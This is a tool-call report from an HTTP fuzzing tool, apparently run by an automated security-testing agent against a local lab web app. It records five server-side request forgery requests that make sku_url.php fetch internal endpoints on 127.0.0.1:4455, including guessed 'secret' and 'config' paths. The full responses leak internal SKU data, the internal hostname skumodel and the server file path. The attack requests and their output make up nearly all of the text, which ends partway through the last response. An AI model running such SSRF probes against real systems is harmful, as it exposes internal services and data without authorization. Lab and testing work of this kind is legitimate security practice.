# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MuDqdOGbDrG8kZLJbzWllSb6Hb
- **Identifier**: ssrf_4455_paths3

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 5
method: GET
packet: "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2F{{params(p)}}"
query: {}
redirect-times: 3
runtime_id: 196f5766-f044-40f7-8334-fdb09f36f98a
timeout: 10
variables:
    p:
        - sku_transfer%2FTRF123
        - sku_transfer%3Fformat%3Dxml
        - sku_validation%3Fsku%3DX
        - secret
        - config
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 802,
      "duration_ms": 53,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 57\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%2FTRF123",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 178,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 802\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_transfer/TRF123\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"success\",\"data\":[{\"sku\":\"TRF123\",\"description\":\"Transferred Item 1\",\"quantity\":60},{\"sku\":\"TRF456\",\"description\":\"Transferred Item 2\",\"quantity\":90},{\"sku\":\"TRF789\",\"description\":\"Transferred Item 3\",\"quantity\":89}]}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-363275691.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 802\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_transfer/TRF123\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"success\",\"data\":[{\"sku\":\"TRF123\",\"description\":\"Transferred Item 1\",\"quantity\":60},{\"sku\":\"TRF456\",\"description\":\"Transferred Item 2\",\"quantity\":90},{\"sku\":\"TRF789\",\"description\":\"Transferred Item 3\",\"quantity\":89}]}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1000,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 804,
      "duration_ms": 37,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 63\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fformat%3Dxml",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 184,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 804\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_transfer?format=xml\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"success\",\"data\":[{\"sku\":\"TRF123\",\"description\":\"Transferred Item 1\",\"quantity\":6},{\"sku\":\"TRF456\",\"description\":\"Transferred Item 2\",\"quantity\":39},{\"sku\":\"TRF789\",\"description\":\"Transferred Item 3\",\"quantity\":1}]}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-851814631.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 804\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_transfer?format=xml\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"success\",\"data\":[{\"sku\":\"TRF123\",\"description\":\"Transferred Item 1\",\"quantity\":6},{\"sku\":\"TRF456\",\"description\":\"Transferred Item 2\",\"quantity\":39},{\"sku\":\"TRF789\",\"description\":\"Transferred Item 3\",\"quantity\":1}]}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1002,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 698,
      "duration_ms": 34,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 60\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation%3Fsku%3DX",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 181,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 698\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_validation?sku=X\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"success\",\"data\":[{\"sku\":\"VAL123\",\"valid\":false},{\"sku\":\"VAL456\",\"valid\":false},{\"sku\":\"VAL789\",\"valid\":false}]}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2546267944.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 698\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_validation?sku=X\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"success\",\"data\":[{\"sku\":\"VAL123\",\"valid\":false},{\"sku\":\"VAL456\",\"valid\":false},{\"sku\":\"VAL789\",\"valid\":false}]}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 896,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 782,
      "duration_ms": 42,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsecret",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 163,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 782\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/secret): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/secret\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-672809575.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 782\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/secret): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/secret\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 980,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 782,
      "duration_ms": 49,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fconfig",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 163,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 782\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/config): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/config\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1364808145.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 782\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/config): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/config\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 980,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-227103406.txt",
  "request_completed_count": 5,
  "request_count": 5,
  "request_sent_count": 5,
  "response_received_count": 5,
  "status_code_distribution": {
    "200": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 5 requests, concurrent=5 ===
[info] [3/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=698 bytes, duration=34ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=804 bytes, duration=37ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=782 bytes, duration=42ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=782 bytes, duration=49ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=802 bytes, duration=53ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-227103406.txt
[info] === Batch Request Summary ===
Total: 5, Sent: 5, Responses: 5, Filtered: 0, Transport errors: 0
Status distribution: map[200:5]

--- Request #1 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 802 bytes
Duration: 53ms
request #1 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 57

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%2FTRF123
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-363275691.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 802

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer/TRF123" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":60},{"sku":"TRF456","description":"Transferred Item 2","quantity":90},{"sku":"TRF789","description":"Transferred Item 3","quantity":89}]}
        </div>
    

</body>
</html>


--- Request #2 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 804 bytes
Duration: 37ms
request #2 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 63

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fformat%3Dxml
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-851814631.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 804

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer?format=xml" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":6},{"sku":"TRF456","description":"Transferred Item 2","quantity":39},{"sku":"TRF789","description":"Transferred Item 3","quantity":1}]}
        </div>
    

</body>
</html>


--- Request #3 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 698 bytes
Duration: 34ms
request #3 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 60

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation%3Fsku%3DX
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2546267944.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 698

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_validation?sku=X" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"VAL123","valid":false},{"sku":"VAL456","valid":false},{"sku":"VAL789","valid":false}]}
        </div>
    

</body>
</html>


--- Request #4 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 782 bytes
Duration: 42ms
request #4 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsecret
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-672809575.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/secret): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/secret" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #5 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 782 bytes
Duration: 49ms
request #5 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

url=http%3A%2F%2F127.0.0.1%3A4455%2Fconfig
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1364808145.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
